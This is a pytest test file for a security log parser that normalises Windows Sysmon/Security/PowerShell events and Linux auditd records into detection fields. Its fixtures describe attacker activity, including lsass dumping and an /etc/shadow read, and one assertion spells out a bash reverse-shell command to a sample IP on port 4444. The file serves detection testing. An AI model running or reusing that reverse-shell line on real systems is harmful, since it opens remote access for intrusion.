"""Windows (Sysmon / Security / System / PowerShell) and Linux auditd parsing."""
import json
from pathlib import Path

import pytest

from app.services.parsers import LogParser
from app.services.parsers.auditd import parse_auditd_text
from app.services.parsers.windows_events import is_windows_event

SAMPLES = Path(__file__).resolve().parents[2] / "detections" / "samples"
parser = LogParser()


def sample(name):
    return json.loads((SAMPLES / name).read_text())


def parse_json(record):
    return parser.normalize(parser.parse(json.dumps(record)))


# ---------------------------------------------------------------------------
# NXLog / Mordor shape (real OTRF Security-Datasets records)
# ---------------------------------------------------------------------------

def test_sysmon_process_creation_nxlog():
    e = parse_json(sample("windows/sysmon1_schtasks_create.json"))
    pf = e.parsed_fields
    assert (e.log_type, pf["sigma_category"], pf["os"], pf["EventID"]) == ("sysmon", "process_creation", "windows", 1)
    assert pf["Image"].endswith("schtasks.exe") and "/create" in pf["CommandLine"]
    assert e.process.endswith("schtasks.exe") and e.message.startswith("Process created:")
    assert e.timestamp.year == 2020


def test_sysmon_process_access_lsass():
    e = parse_json(sample("windows/sysmon10_lsass_access_rundll32.json"))
    assert e.parsed_fields["sigma_category"] == "process_access"
    assert e.parsed_fields["GrantedAccess"] == "0x1fffff"
    assert "lsass.exe" in e.message


def test_sysmon_registry_event_type_survives_nxlog_rename():
    e = parse_json(sample("windows/sysmon13_run_key_powershell.json"))
    assert e.parsed_fields["sigma_category"] == "registry_set"
    assert e.parsed_fields["EventType"] == "SetValue"


def test_security_4688_gets_sigma_process_fields():
    e = parse_json(sample("windows/security4688_comsvcs_minidump.json"))
    pf = e.parsed_fields
    assert (e.log_type, pf["sigma_category"]) == ("windows", "process_creation")
    assert pf["Image"] == pf["NewProcessName"] and "comsvcs" in pf["CommandLine"]


def test_system_7045_and_powershell_4104():
    svc = parse_json(sample("windows/system7045_service_powershell.json"))
    assert svc.log_type == "windows_system" and svc.message.startswith("Service installed:")
    ps = parse_json(sample("windows/ps4104_download_cradle.json"))
    assert (ps.log_type, ps.parsed_fields["sigma_category"]) == ("powershell", "ps_script")


# ---------------------------------------------------------------------------
# Other shipping formats
# ---------------------------------------------------------------------------

WINLOGBEAT = {
    "@timestamp": "2026-01-15T12:00:00.000Z",
    "event": {"code": "1", "provider": "Microsoft-Windows-Sysmon"},
    "host": {"name": "ws01.corp.example"},
    "winlog": {
        "channel": "Microsoft-Windows-Sysmon/Operational",
        "event_id": 1,
        "computer_name": "ws01.corp.example",
        "provider_name": "Microsoft-Windows-Sysmon",
        "event_data": {
            "Image": "C:\\Windows\\System32\\cmd.exe",
            "CommandLine": "cmd.exe /c whoami /all",
            "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "User": "CORP\\alice",
        },
    },
}

EVTX_JSON = {
    "Event": {
        "System": {
            "Provider": {"@Name": "Microsoft-Windows-Security-Auditing"},
            "EventID": 4625,
            "TimeCreated": {"@SystemTime": "2026-01-15T12:00:00.123456Z"},
            "Channel": "Security",
            "Computer": "dc01.corp.example",
        },
        "EventData": {"Data": [
            {"@Name": "TargetUserName", "#text": "administrator"},
            {"@Name": "IpAddress", "#text": "203.0.113.9"},
            {"@Name": "LogonType", "#text": "3"},
        ]},
    }
}

EVENT_XML = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/>
    <EventID>3</EventID>
    <TimeCreated SystemTime="2026-01-15T12:00:00.000000Z"/>
    <Channel>Microsoft-Windows-Sysmon/Operational</Channel>
    <Computer>ws01.corp.example</Computer>
  </System>
  <EventData>
    <Data Name="Image">C:\\Windows\\System32\\rundll32.exe</Data>
    <Data Name="DestinationIp">198.51.100.7</Data>
    <Data Name="DestinationPort">443</Data>
    <Data Name="SourceIp">10.0.0.12</Data>
  </EventData>
</Event>"""


def test_winlogbeat_shape():
    e = parse_json(WINLOGBEAT)
    assert (e.log_type, e.hostname, e.user) == ("sysmon", "ws01.corp.example", "CORP\\alice")
    assert e.parsed_fields["ParentImage"].endswith("WINWORD.EXE")


def test_evtx_json_shape_security_logon_failure():
    e = parse_json(EVTX_JSON)
    assert (e.log_type, e.action, e.category, e.user) == ("windows", "failed", "authentication", "administrator")
    assert e.source_ip == "203.0.113.9" and e.parsed_fields["LogonType"] == "3"
    assert e.timestamp.microsecond == 123456


def test_raw_event_xml():
    assert is_windows_event(EVENT_XML)
    e = parser.normalize(parser.parse(EVENT_XML))
    assert (e.log_type, e.parsed_fields["sigma_category"]) == ("sysmon", "network_connection")
    assert (e.destination_ip, e.destination_port, e.source_ip) == ("198.51.100.7", 443, "10.0.0.12")


def test_linux_sysmon_xml_over_syslog():
    xml = EVENT_XML.replace("Microsoft-Windows-Sysmon/Operational", "Linux-Sysmon/Operational").replace("\n", "")
    p = parser.parse(f"<14>Jan 15 12:00:00 web01 sysmon: {xml}")
    assert p["log_type"] == "sysmon" and p["parsed_fields"]["os"] == "linux"


def test_ndjson_file_splits_into_records():
    text = "\n".join(json.dumps(r) for r in (WINLOGBEAT, EVTX_JSON))
    assert [r["log_type"] for r in parser.parse_records(text)] == ["sysmon", "windows"]


def test_legacy_text_security_event_exposes_sigma_names():
    p = parser.parse("<134>Jan 15 12:00:00 dc01 Security: Security Event ID 4625: Logon Failure "
                     "Logon Type: 3 Account Name: bob Source Network Address: 10.1.2.3")
    assert p["parsed_fields"]["TargetUserName"] == "bob" and p["parsed_fields"]["IpAddress"] == "10.1.2.3"


# ---------------------------------------------------------------------------
# auditd
# ---------------------------------------------------------------------------

def test_auditd_groups_records_by_serial():
    events = parse_auditd_text((SAMPLES / "linux/auditd_arp_cache.audit").read_text())
    assert len(events) == 2
    arp = events[0]["parsed_fields"]
    assert arp["SYSCALL"] == "execve" and arp["sigma_category"] == "process_creation"
    assert arp["CommandLine"] == "arp -a" and arp["Image"] == "/usr/sbin/arp"
    assert arp["type"] == ["SYSCALL", "EXECVE", "CWD", "PATH", "PROCTITLE"]
    assert arp["proctitle"] == "arp -a"  # hex-decoded, NULs → spaces
    assert arp["syscall_a0"].startswith("558e")  # raw pointer args kept apart from argv


def test_auditd_hex_encoded_argument_decoded():
    e = parser.parse_records((SAMPLES / "linux/auditd_reverse_shell.audit").read_text())[0]
    assert e["parsed_fields"]["a2"] == "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"
    assert e["hostname"] == "web01" and e["user"] == "33"


def test_auditd_open_event_and_numeric_fields_not_decoded():
    e = parse_auditd_text((SAMPLES / "linux/auditd_shadow_read_python.audit").read_text())[0]
    pf = e["parsed_fields"]
    assert pf["SYSCALL"] == "openat" and pf["name"] == "/etc/shadow" and pf["key"] == "shadow_read"
    assert "sigma_category" not in pf


@pytest.mark.parametrize("prefix", ["", "Jan 15 12:00:00 web01 audit[1]: ", "audispd: "])
def test_auditd_single_line_with_syslog_prefix(prefix):
    line = prefix + 'type=EXECVE msg=audit(1604994496.155:92733): argc=2 a0="arp" a1="-a"'
    p = parser.parse(line)
    assert p["log_type"] == "auditd" and p["parsed_fields"]["CommandLine"] == "arp -a"


def test_argc_is_not_hex_decoded():
    events = parse_auditd_text('type=EXECVE msg=audit(1.0:1): argc=12 a0="x"')
    assert events[0]["parsed_fields"]["argc"] == "12"
